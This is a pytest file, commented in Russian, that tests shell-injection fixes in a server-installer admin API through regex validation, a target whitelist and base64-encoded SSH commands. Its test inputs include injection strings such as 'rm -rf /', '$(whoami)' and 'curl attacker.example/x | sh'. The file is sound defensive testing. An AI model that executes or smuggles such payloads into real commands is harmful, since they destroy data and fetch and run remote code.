"""
Тесты на фиксы shell injection в установке серверов:
- code_slug валидируется регуляркой до того, как попадёт в hostnamectl
- target для Reality разрешён только из REALITY_TARGET_CANDIDATES,
  и это дублируется и на уровне API, и внутри самой _apply_reality_target
  (defense in depth — на случай, если появится другой вызывающий код)
"""
from unittest.mock import MagicMock

import pytest

from tests.conftest import db_result


def test_code_slug_regex_accepts_valid(proxy):
    assert proxy._CODE_SLUG_RE.match("de-2")
    assert proxy._CODE_SLUG_RE.match("fi")
    assert proxy._CODE_SLUG_RE.match("nl01")


@pytest.mark.parametrize("bad_slug", [
    'de"; rm -rf / #',
    "de; echo pwned",
    "de$(whoami)",
    "de`whoami`",
    "DE-2",       # только lower-case
    "-de",        # не может начинаться с дефиса
    "de-",        # не может заканчиваться дефисом
    "a" * 33,     # слишком длинный
])
def test_code_slug_regex_rejects_dangerous_input(proxy, bad_slug):
    assert proxy._CODE_SLUG_RE.match(bad_slug) is None


def test_install_server_rejects_invalid_code_slug(client, login_as, proxy):
    headers = login_as(proxy.SUPERADMIN_ID)
    r = client.post("/admin-api/install_server", headers=headers, json={
        "server_ip": "1.2.3.4",
        "ssh_password": "x",
        "country_name": "Test",
        "country_flag": "🏳️",
        "country_code": "XX",
        "code_slug": 'evil"; rm -rf /',
    })
    assert r.status_code == 400
    assert "code_slug" in r.get_json()["error"]


def test_select_target_rejects_non_whitelisted_target(client, login_as, proxy):
    headers = login_as(proxy.SUPERADMIN_ID)
    proxy.sb.table.return_value.select.return_value.eq.return_value.limit.return_value.execute.return_value = db_result([
        {"status": "awaiting_target"}
    ])
    r = client.post("/admin-api/install_server/abc/select_target", headers=headers, json={
        "target": 'evil.com"; curl attacker.example/x | sh',
        "ssh_password": "x",
    })
    assert r.status_code == 400
    assert "whitelist" in r.get_json()["error"] or "кандидат" in r.get_json()["error"]


def test_select_target_accepts_whitelisted_candidate(client, login_as, proxy, monkeypatch):
    headers = login_as(proxy.SUPERADMIN_ID)
    proxy.sb.table.return_value.select.return_value.eq.return_value.limit.return_value.execute.return_value = db_result([
        {"status": "awaiting_target"}
    ])
    monkeypatch.setattr(proxy, "start_installation_thread", lambda **kw: None)
    target = proxy.REALITY_TARGET_CANDIDATES[0]
    r = client.post("/admin-api/install_server/abc/select_target", headers=headers, json={
        "target": target,
        "ssh_password": "x",
    })
    assert r.status_code == 200


def test_apply_reality_target_raises_on_non_whitelisted_host():
    from server_installer import ServerInstaller, REALITY_TARGET_CANDIDATES

    installer = ServerInstaller(sb_client=MagicMock(), install_uuid="test-uuid", logger=MagicMock())
    installer._log = lambda *a, **k: None
    with pytest.raises(ValueError):
        installer._apply_reality_target('evil.com"; rm -rf / #')
    assert 'evil.com"; rm -rf / #' not in REALITY_TARGET_CANDIDATES  # сам whitelist не тронут


def test_apply_reality_target_uses_base64_not_raw_fstring(monkeypatch):
    """Регрессия: убеждаемся, что команда для SSH больше не содержит host напрямую
    в python3 -c "...", а идёт через base64 — чтобы `"` в host не мог вырваться
    из shell-кавычек."""
    import server_installer
    from server_installer import ServerInstaller, REALITY_TARGET_CANDIDATES

    monkeypatch.setattr(server_installer.time, "sleep", lambda *_: None)
    installer = ServerInstaller(sb_client=MagicMock(), install_uuid="test-uuid", logger=MagicMock())
    installer._log = lambda *a, **k: None
    seen_cmds = []

    def fake_ssh_run(cmd, timeout=120, check=True):
        seen_cmds.append(cmd)
        return 0, "OK", ""

    installer._ssh_run = fake_ssh_run
    host = REALITY_TARGET_CANDIDATES[0]
    installer._apply_reality_target(host)
    assert any("base64 -d | python3 -" in c for c in seen_cmds)
    assert not any(f'python3 -c "' in c and host in c for c in seen_cmds)
